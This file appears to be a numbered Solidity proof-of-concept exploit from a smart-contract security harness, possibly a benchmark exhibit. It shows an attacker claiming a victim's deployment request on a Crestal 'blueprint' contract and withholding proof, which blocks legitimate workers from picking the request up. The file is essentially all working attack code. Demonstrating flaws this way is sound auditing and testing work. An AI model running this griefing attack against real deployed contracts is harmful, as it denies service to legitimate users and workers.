// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract Exploit_509_L01_r1 is ExhibitHarness {
    address internal constant VICTIM = address(0xBEEF);
    address internal constant WORKER1 = address(0xB0B1);
    address internal constant WORKER2 = address(0xB0B2);
    address internal constant ATTACKER = address(0xA77AC);

    function _createDeployment(address user, bytes32 pid, string memory proposal)
        private
        returns (bytes32 req)
    {
        vm.prank(user);
        req = blueprint.createProjectIDAndDeploymentRequest(pid, proposal, "https://app.crestal.network");
    }

    function _pickupData(bytes32 pid, bytes32 req) private pure returns (bytes memory) {
        return abi.encodeWithSignature("submitDeploymentRequest(bytes32,bytes32)", pid, req);
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);

        _victim(VICTIM);
        _attacker(ATTACKER);
        _protocol(address(blueprint));

        bytes32 pid1 = bytes32(uint256(0x1001));
        bytes32 pid2 = bytes32(uint256(0x1002));

        bytes32 req1 = _createDeployment(VICTIM, pid1, "proposal-one");
        bytes32 req2 = _createDeployment(VICTIM, pid2, "proposal-two");

        // Pre-attack: a legitimate worker can pick up a fresh request.
        vm.prank(WORKER1);
        bool okBefore = _probe("workerPickup", address(blueprint), _pickupData(pid1, req1));
        assertTrue(okBefore, "legitimate pickup before attack failed");

        // Attack: attacker claims the second request and withholds proof.
        vm.prank(ATTACKER);
        blueprint.submitDeploymentRequest(pid2, req2);

        (, address assigned) = blueprint.requestDeploymentStatus(req2);
        assertEq(assigned, ATTACKER, "attacker was not assigned as worker");

        // Post-attack: a fresh legitimate worker cannot pick up the stuck request.
        vm.prank(WORKER2);
        bool okAfter = _probe("workerPickup", address(blueprint), _pickupData(pid2, req2));
        assertFalse(okAfter, "fresh worker pickup should be blocked by attacker");
    }
}
